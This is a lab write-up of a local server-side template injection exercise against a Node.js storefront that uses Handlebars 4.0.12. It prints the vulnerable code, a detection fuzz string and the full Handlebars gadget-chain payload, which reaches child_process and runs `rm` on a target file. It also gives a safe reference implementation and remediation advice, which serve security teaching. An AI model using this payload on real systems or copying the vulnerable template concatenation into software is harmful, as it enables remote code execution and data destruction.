# Server-Side Template Injection in an Unknown Language with a Documented Exploit

## Origin and objective

This lab is a local reimplementation of the PortSwigger Web Security Academy lab [Server-side template injection in an unknown language with a documented exploit](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit).

The application is a storefront whose `message` query parameter is concatenated directly into a Handlebars template source string, compiled, and executed server-side on every request. The template engine is deliberately not named anywhere in the UI — identifying it is part of the challenge. The objective is to delete the file `/home/carlos/morale.txt` using the documented Handlebars exploit publicly posted by @Zombiehelp54.

This is a JavaScript (Node.js/Handlebars) SSTI that escalates to arbitrary command execution:

- SSTI (Server-Side Template Injection) occurs when user input is evaluated as template code instead of data.
- The "unknown language" angle means the engine must be fingerprinted from error messages and behavior before a working exploit can be chosen.
- The documented exploit reaches the JavaScript `Function` constructor through the prototype chain of string methods, then builds and invokes an anonymous function that calls `require('child_process')`.

Relevant files:

- [Vulnerable source: app/server.js](app/server.js)
- [Detection fuzz string: tests/01-detect-fuzz.txt](tests/01-detect-fuzz.txt)
- [Documented exploit: tests/02-exploit-handlebars.hbs](tests/02-exploit-handlebars.hbs)
- [URL-encoded payload: tests/03-exploit-urlencoded.txt](tests/03-exploit-urlencoded.txt)
- [Target file: secret/morale.txt](secret/morale.txt)
- [Safe reference implementation: secure-reference/secure-server.js](secure-reference/secure-server.js)

## Start the lab with Docker

From PowerShell, inside the SSTI topic folder:

~~~powershell
docker compose up --build -d
~~~

Open [http://localhost:8005](http://localhost:8005) (vulnerable) and, for comparison, [http://localhost:8006](http://localhost:8006) (fixed variant). Click the first product's "View details" — the request that comes back carries a `message` parameter which is where the injection point lives.

Stop the lab with:

~~~powershell
docker compose down
~~~

## Normal request baseline

The out-of-stock link on the home page points to:

~~~
GET /?message=Sadly this product is out of stock
~~~

![Step 1 - baseline with a normal message](evidence/step-1-baseline.png)

The response renders `Unfortunately this product is out of stock: Sadly this product is out of stock` above the product catalog. This baseline matters: it proves the value of `message` is reflected in the HTML, so whatever the server does with it also happens for malicious values.

## Root cause in the vulnerable code

The vulnerable source is [app/server.js](app/server.js). The injection point is a single function:

~~~js
// ⚠ VULNERABLE: attacker-controlled input is spliced into the
// Handlebars template SOURCE, then compiled and executed server-side.
const source = 'Unfortunately this product is out of stock: ' + message;
const template = handlebars.compile(source);
stockNote = template({});
~~~

Two things make this a server-side template injection instead of a harmless echo:

1. **`message` becomes template source, not data.** The string is concatenated into the template text before `handlebars.compile()` parses it. Anything the attacker sends will be parsed as Handlebars markup. If the value were instead passed as a template *variable* (`{{message}}`), Handlebars would HTML-escape it and the attack would not work.
2. **The template is compiled and executed on the server for every request.** `handlebars.compile()` parses the source into Handlebars' internal AST, and calling the returned function renders it. Normal text renders as text; template syntax is interpreted; and a documented gadget chain can reach arbitrary JavaScript.

A supporting condition also matters. The payload ultimately builds an anonymous function with the `Function` constructor and invokes it. Functions created this way run in Node's *global* scope, where the CommonJS `require` is normally invisible. Like the original lab environment, this app deliberately leaves `require` reachable (`global.require = require;`), which is exactly what the documented payload depends on:

~~~js
// ⚠ VULNERABLE (supporting condition): makes `require('child_process')`
// resolvable inside functions created by the template's Function-constructor
// chain. The original lab environment behaves the same way — without this,
// the documented exploit fails with "require is not defined".
global.require = require;
~~~

In short: the app compiles attacker-controlled template source with a JavaScript template engine whose runtime allows the documented gadget chain, and `require` is visible to the generated functions. Removing either condition breaks the exploit.

## Reproduce the vulnerability step by step

The original PortSwigger lab is designed to be solved without knowing the engine upfront. This section walks through that process: detect, identify, research, adapt, encode, execute.

### Step 1 — Establish a baseline

Send a normal message value (see above). Result: the text is reflected. This shows the parameter is echoed into the page, but gives no proof of evaluation yet.

### Step 2 — Detect template syntax evaluation

Send a fuzz string containing template syntax from many engines at once (the classic PortSwigger detect payload):

~~~text
${{<%[%'"}}%\
~~~

URL-encoded:

~~~
GET /?message=%24%7b%7b%3c%25%5b%25%27%22%7d%7d%25%5c
~~~

![Step 2 - fuzz string produces a parser error naming Handlebars](evidence/step-2-fuzz-error.png)

The response contains a parser error instead of a graceful reflection:

~~~
Parse error on line 1:
...is out of stock: ${{<%[%'"}}%\
-----------------------^
Expecting 'ID', 'STRING', 'NUMBER', 'BOOLEAN', 'UNDEFINED', 'NULL', 'DATA', got 'INVALID'
~~~

Two conclusions come from this:

1. The application is evaluating template syntax server-side (SSTI is confirmed, this is not a static reflection).
2. The error vocabulary — `Expecting 'ID', 'STRING', 'NUMBER', ...` — is the Handlebars parser's token grammar. Handlebars is a JavaScript template engine, so the backend is Node.js (or another JS runtime). The "unknown language" of the original lab is JavaScript, and the unknown engine is Handlebars.

### Step 3 — Confirm the engine and note the version constraint

Submitting something like `{{7*7}}` fails to parse in Handlebars (it has no built-in arithmetic expressions in `{{...}}`), which reinforces that we are dealing with a real parser, not an evaluator like JavaScript's own template literals: the payload must speak Handlebars.

A crucial detail for the white-box study: this payload class targets **Handlebars ≤ 4.0.x**. The exact chain must walk the prototype to reach `String.prototype.sub`, `String.prototype.split`, and their `.constructor`. Handlebars 4.7.0 introduced proto-access whitelisting (`allowedProtoProperties` / `allowedProtoMethods`) that silently denies those lookups, which is why this lab pins `"handlebars": "4.0.12"` in [app/package.json](app/package.json). On a modern Handlebars, the same payload simply renders nothing instead of executing.

### Step 4 — Find the documented exploit

Searching for `Handlebars server-side template injection` leads to the widely reproduced exploit originally posted by @Zombiehelp54. It abuses two JavaScript facts:

- Every function's `constructor` is the `Function` constructor. In Handlebars, `"s".sub` resolves to `String.prototype.sub` — a function — so `lookup "s".sub "constructor"` returns the `Function` constructor itself.
- Handlebars auto-invokes function-valued paths, and strings expose the `split` method. `{{#with split}}` (with `this` = `"e"`) calls `"e".split()` producing the array `["e"]`; `{{#with string.split}}` (with `string` = `"s"`) similarly calls `"s".split()`.

The payload uses those arrays as workspaces (`conslist`, `codelist`) and `{{this.pop}}` / `{{this.push}}` as stack operations:

1. `conslist` starts as the array `["e"]` produced by the auto-invoked `split`.
2. `{{this.push (lookup string.sub "constructor")}}` pushes the `Function` constructor into the workspace.
3. `{{this.push "...code..."}}` later pushes the attacker's JavaScript source string into `codelist`.
4. `{{#each conslist}}` iterates the collected constructors, and for each one `{{#with (string.sub.apply 0 codelist)}}` applies the code list, building an anonymous function whose body is our source.
5. `{{this}}` invokes that function — arbitrary JavaScript execution on the server.

The chain is completely self-contained in the template: no helpers, no pre-registered functions, just the string prototype reaching the `Function` constructor.

### Step 5 — Adapt the exploit to the lab objective

The original public payload runs a benign command (e.g. `id` or `rm /tmp/f`). This lab needs the file `/home/carlos/morale.txt` deleted, so the code string inside the payload is changed to:

~~~js
return require('child_process').exec('rm /home/carlos/morale.txt');
~~~

The full template is in [tests/02-exploit-handlebars.hbs](tests/02-exploit-handlebars.hbs):

~~~handlebars
wrtz{{#with "s" as |string|}}
    {{#with "e"}}
        {{#with split as |conslist|}}
            {{this.pop}}
            {{this.push (lookup string.sub "constructor")}}
            {{this.pop}}
            {{#with string.split as |codelist|}}
                {{this.pop}}
                {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
                {{this.pop}}
                {{#each conslist}}
                    {{#with (string.sub.apply 0 codelist)}}
                        {{this}}
                    {{/with}}
                {{/each}}
            {{/with}}
        {{/with}}
    {{/with}}
{{/with}}
~~~

The literal `wrtz` at the start is harmless filler that gives the page some visible output (the original author's marker); the execution happens inside the `{{#with ...}}...{{/with}}` chain.

### Step 6 — URL-encode and fire

The message parameter value must be URL-encoded before being placed in the request line. Line breaks are encoded as `%0d%0a` (CRLF). The ready-made request is in [tests/03-exploit-urlencoded.txt](tests/03-exploit-urlencoded.txt) and looks like:

~~~
GET /?message=wrtz%7b%7b%23%77%69%74%68%20%22%73%22%20%61%73%20%7c%73%74%72%69%6e%67%7c%7d%7d%0d%0a...
~~~

Fire it at the vulnerable lab:

![Step 3 - exploit payload fired in the browser](evidence/step-3-exploit-fired.png)

Reloading the home page afterwards shows the solved indicator:

![Step 4 - solved banner after morale.txt was deleted](evidence/step-4-solved.png)

The lab is solved: the generated function executed `rm /home/carlos/morale.txt`, and the app — which checks `fs.existsSync('/home/carlos/morale.txt')` on every request — now renders `Congratulations, you solved the lab!`. You can confirm the artifact directly:

~~~powershell
docker compose exec lab-01-ssti-handlebars ls /home/carlos/
~~~

The directory is empty. The same payload submitted to the fixed variant (port 8006) renders as inert text and leaves the file intact:

![Step 5 - fixed variant treats the payload as literal text](evidence/step-5-secure-variant.png)

## Detailed attack data flow

~~~text
[1] Attacker / browser
    GET /?message=<url-encoded Handlebars payload>
          |
          v
[2] Express route handler (app/server.js)
    const message = req.query.message
          |
          v
[3] Vulnerable sink
    handlebars.compile('Unfortunately this product is out of stock: ' + message)
    -> the payload string becomes template SOURCE
          |
          v
[4] Handlebars parser + runtime (4.0.12)
    - function-valued paths are auto-invoked
    - {{#with split}}       -> "e".split()  -> ["e"]            (conslist)
    - {{#with string.split}}-> "s".split()  -> ["s"]            (codelist)
    - lookup "s".sub "constructor" -> Function constructor
          |
          v
[5] Workspace operations
    conslist.push(Function)   ('constructor' via prototype chain)
    codelist.push('<js code>')  (our command source)
          |
          v
[6] Function constructor gadget
    string.sub.apply(0, codelist) -> Function(codelist[0])
    {{#each conslist}} {{#with (...apply 0 codelist)}}{{this}}{{/with}}
    -> anonymous function created and INVOKED with {{this}}
          |
          v
[7] Arbitrary code execution in Node global scope
    require('child_process').exec('rm /home/carlos/morale.txt')
    (require is reachable because global.require = require)
          |
          v
[8] Outcome
    /home/carlos/morale.txt deleted
    next GET / renders the "solved" banner
~~~

The exploit requires four conditions to line up:

~~~text
Attacker controls template SOURCE (message concatenation)
        +
Engine evaluates attacker-supplied template code
        +
Prototype-chain access to the Function constructor (Handlebars ≤ 4.0.x)
        +
require reachable from generated functions (global.require)
        =
SSTI -> arbitrary JavaScript execution
~~~

Removing any of these breaks the chain.

## Vulnerable code versus safe code

The intentionally vulnerable implementation is [app/server.js](app/server.js). The safe reference is [secure-reference/secure-server.js](secure-reference/secure-server.js), which starts on port 8006 and keeps `morale.txt` intact.

| Security concern | Vulnerable implementation | Safe implementation |
| --- | --- | --- |
| User input position | Spliced into template **source** before compile | Passed as template **data** (`{{message}}`) |
| Template compilation | Recompiled per request with attacker input | Compiled once at startup, reused for all requests |
| Output encoding | Raw template output inserted into HTML | Handlebars HTML-escapes `{{message}}` by default |
| `require` exposure | `global.require = require;` | Not exposed |
| Error handling | Parser errors reflected to the client (fingerprinting) | Only normal rendering |
| Version | Handlebars 4.0.12 (gadget chain reachable) | Same engine — but user input never becomes source |

The key difference in code:

~~~js
// VULNERABLE: input becomes template source.
const source = 'Unfortunately this product is out of stock: ' + message;
const template = handlebars.compile(source);
stockNote = template({});
~~~

~~~js
// SAFE: input becomes template data; the template itself is fixed.
const stockTemplate = handlebars.compile(
    '<div class="stock-note">Unfortunately this product is out of stock: {{message}}</div>'
);
const stockNote = stockTemplate({ message });
~~~

Even with the same Handlebars version, the safe variant is not exploitable: the attacker's string never enters the template parser, so no constructors can be reached and nothing is evaluated. Handlebars' default escaping also neutralizes any HTML/JS breaking out of the text node.

## Remediation guidance

1. **Never concatenate user input into template source.** Compile templates once, and pass user data only through the template context/data object.
2. If input must appear in output, rely on the template engine's auto-escaping (`{{expr}}` in Handlebars) rather than raw triple-stash `{{{expr}}}` or source interpolation.
3. Upgrade the template engine. Handlebars 4.7.0+ restricts prototype access by default; staying current removes an entire class of documented gadget chains even if a concatenation bug is missed.
4. Do not expose `require`, `process`, or `global` to template execution contexts; run any third-party template rendering inside a properly sandboxed `vm` with no Node globals.
5. Validate/allowlist the `message` parameter (free-text is not needed here — a closed set of stock messages would suffice).
6. Never reflect parser error messages to the client; log details server-side and return a generic message. Error verbosity is exactly what turns an unknown engine into an identified target.
7. Run the service with least privilege and read-only access where commands should never be issued.

## Conclusion

The investigation does not begin with a payload. It starts with a reflected parameter, confirms template evaluation with a multi-engine fuzz string, fingerprints the engine from its parser error vocabulary, identifies the version constraint (proto-access whitelisting vs. the documented chain), finds the public exploit, adapts its code string to the lab objective, URL-encodes it, and only then fires it.

When an application compiles attacker-controlled template source with a JavaScript engine that still permits prototype-chain access, and `require` is reachable from generated functions, a documented Handlebars gadget can escalate a reflected parameter into arbitrary command execution.